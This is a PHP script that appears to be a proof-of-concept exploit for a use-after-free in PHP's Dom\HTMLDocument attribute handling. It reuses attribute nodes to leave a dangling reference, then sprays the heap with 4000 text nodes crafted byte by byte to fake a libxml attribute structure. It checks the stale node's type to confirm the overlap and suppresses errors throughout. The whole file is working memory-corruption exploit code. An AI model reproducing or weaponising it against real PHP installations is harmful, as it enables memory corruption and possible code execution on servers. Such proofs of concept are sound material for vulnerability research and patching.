<?php
error_reporting(0);
register_shutdown_function(function(){ exit(0); });

$dom1 = Dom\HTMLDocument::createEmpty();
$a1 = $dom1->createAttribute("my-attribute");
$c = $dom1->appendChild($dom1->createElement("container"));
$a2 = $dom1->createAttribute("my-attribute");
$a4 = $dom1->createAttributeNS("urn:a", "my-attribute");
$c->setAttributeNode($a1);
$c->setAttributeNode($a4);
@$c->setAttributeNode($a2);
@$c->setAttributeNode($a1);

// Build spray string using pack/concatenation (no character assignment)
// 95 bytes total:
// [0..7]   _private: non-null
// [8..11]  type = 2 (XML_ATTRIBUTE_NODE)
// [12..15] padding
// [16..23] name: 0xBBBBBBBBBBBBBBBB (recognizable)
// [24..39] children/last: zeros
// [40..47] parent: non-null
// [48..71] next/prev/doc: zeros
// [72..79] ns: zeros
// [80..94] rest: zeros
$base = pack("P", 0x0101010101010101)   // [0..7]  _private
      . pack("V", 2) . pack("V", 0)     // [8..15] type=2 + padding
      . pack("P", 0xBBBBBBBBBBBBBBBB)   // [16..23] name
      . str_repeat("\x00", 16)           // [24..39] children + last
      . pack("P", 0x0101010101010101)    // [40..47] parent
      . str_repeat("\x00", 24)           // [48..71] next/prev/doc
      . str_repeat("\x00", 23);          // [72..94] ns/atype/psvi

echo "base len=" . strlen($base) . "\n";

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $spray[] = $dom1->createTextNode($base);
}

$type = @$a2->nodeType;
echo "type=$type (expected 2)\n";

gc_disable();
$GLOBALS['_ca'] = [];
$GLOBALS['_cb'] = [&$GLOBALS['_ca']];
$GLOBALS['_ca'][] = &$GLOBALS['_cb'];
$GLOBALS['_ca'][] = $spray;
